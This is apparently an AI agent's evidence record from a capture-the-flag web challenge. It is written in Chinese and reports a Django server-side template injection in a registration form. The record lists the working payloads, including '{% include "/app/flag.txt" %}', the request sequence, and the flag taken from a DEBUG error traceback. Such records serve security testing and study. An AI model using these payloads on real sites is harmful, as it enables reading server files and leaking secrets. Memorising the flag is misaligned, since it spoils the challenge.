# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## SSTI 漏洞确认与 Flag 获取\n\n### 注入点\n- URL: /accounts/register/step3/\n- 字段: step1 POST 的 name 参数\n- 渲染位置: `\u003cscript\u003ealert(\"Hello {name}. Just Now up to 50% OFF \")\u003c/script\u003e`\n\n### 漏洞根因\n源码 `accounts/views.py` line 64: `return HttpResponse(template.render({'flag':flag}, request))`\n- name 字段通过 Python `%s` 格式化拼入模板字符串，Django 模板引擎将用户输入作为模板源码编译执行\n- View 将 `flag` 变量传入模板 context\n\n### 利用过程\n1. `{{ request.session.items }}` → 200，证明 `{{ }}` 变量语法可用\n2. `{% include \"base.html\" %}` → 200，证明 `{% %}` 标签语法可用\n3. `{% include \"/app/flag.txt\" %}` → 500 DEBUG 错误页，触发 TemplateDoesNotExist\n4. 从 500 错误页 traceback context 变量中提取 flag\n\n### Flag\n```\nflag{98d2361b-f883-4daa-93f7-cb5c91a32c69}\n```\n\n### 完整证据链\n- 触发请求: POST /accounts/register/step1/ (name={% include \"/app/flag.txt\" %}, password=SstiTest123!, csrfmiddlewaretoken=N6tybZ6F2qvBgCdMHka1s9NkdWUfbWKFthKeAZtXpoLFgcsd1aYxDfVjtadlHfPk)\n- 后续请求: GET step2 → POST step2 → GET step3\n- 最终响应: 500 Internal Server Error, body 104373 bytes\n- 关键上下文: `[{'True': True, 'False': False, 'None': None}, {}, {}, {'flag': '\"flag{98d2361b-f883-4daa-93f7-cb5c91a32c69}\"'}]`\n- 源码泄露: `template.render({'flag':flag}, request)` at /app/accounts/views.py:64","identifier":"ssti_flag_retrieved","next_movements":[{"content":"从500错误页traceback中提取到flag: flag{98d2361b-f883-4daa-93f7-cb5c91a32c69}","id":"ssti_flag_retrieved","op":"done"}]}
```

